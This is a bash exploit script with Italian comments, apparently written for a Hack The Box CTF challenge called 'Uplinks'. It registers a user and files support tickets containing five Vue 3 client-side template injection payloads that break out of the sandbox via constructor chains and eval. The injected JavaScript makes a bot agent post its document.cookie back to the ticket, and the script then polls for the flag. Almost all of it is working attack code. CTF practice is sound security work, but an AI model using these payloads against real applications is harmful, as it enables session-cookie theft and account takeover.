#!/bin/bash
# EXPLOIT Uplinks: Vue 3 CSTI nella vista agente -> esfiltra il cookie-flag.
# Prova piu' payload Vue 3; l'agente risponde al nostro ticket con document.cookie.
B="${B:-http://154.57.164.78:39263}"
U="pwn$RANDOM"; P="Passw0rd!123"; C="cj_pwn.txt"

echo "[*] Registro e login come ${U}..."
curl -s -o /dev/null -c "$C" "$B/register" \
  --data-urlencode "username=${U}" --data-urlencode "password=${P}" --data-urlencode "account=Pine Street Cafe"
curl -s -o /dev/null -c "$C" -b "$C" "$B/login" \
  --data-urlencode "username=${U}" --data-urlencode "password=${P}"

# JS che l'agente deve eseguire: risponde al ticket corrente con document.cookie
JS="fetch(location.pathname+'/reply',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({message:document.cookie})})"

# Candidati Vue 3 CSTI (sandbox escape differenti)
declare -a PAYLOADS=(
  "{{({}).constructor.constructor(\"${JS}\")()}}"
  "{{constructor.constructor(\"${JS}\")()}}"
  "{{[].constructor.constructor(\"${JS}\")()}}"
  "{{_openBlock.constructor(\"${JS}\")()}}"
  "{{\$el.ownerDocument.defaultView.eval(\"${JS}\")}}"
)

IDS=()
for pl in "${PAYLOADS[@]}"; do
  loc=$(curl -s -D - -o /dev/null -b "$C" "$B/tickets" \
    --data-urlencode "subject=help" \
    --data-urlencode "issueType=Outage" \
    --data-urlencode "affectedService=Home fiber" \
    --data-urlencode "priority=Normal" \
    --data-urlencode "message=${pl}" \
    | grep -i '^location:' | tr -d '\r' | awk '{print $2}')
  id=$(echo "$loc" | grep -oE '[0-9]+')
  IDS+=("$id")
  echo "[*] Ticket ${id} <- payload: ${pl:0:40}..."
done

echo "[*] Attendo i bot e controllo le risposte..."
for i in $(seq 1 20); do
  sleep 2
  for id in "${IDS[@]}"; do
    msgs=$(curl -s -b "$C" "$B/api/tickets/${id}/messages")
    flag=$(echo "$msgs" | grep -oE 'HTB\{[^}]*\}' | head -1)
    if [[ -n "$flag" ]]; then
      echo; echo "################# FLAG (ticket ${id}) #################"
      echo "$flag"
      echo "#####################################################"
      exit 0
    fi
    if echo "$msgs" | grep -q 'network.care.agent'; then
      echo "[*] Ticket ${id}: risposta agente -> $msgs"
    fi
  done
done
echo "[-] Nessuna flag entro il timeout."
for id in "${IDS[@]}"; do echo "--- ticket $id:"; curl -s -b "$C" "$B/api/tickets/${id}/messages"; echo; done
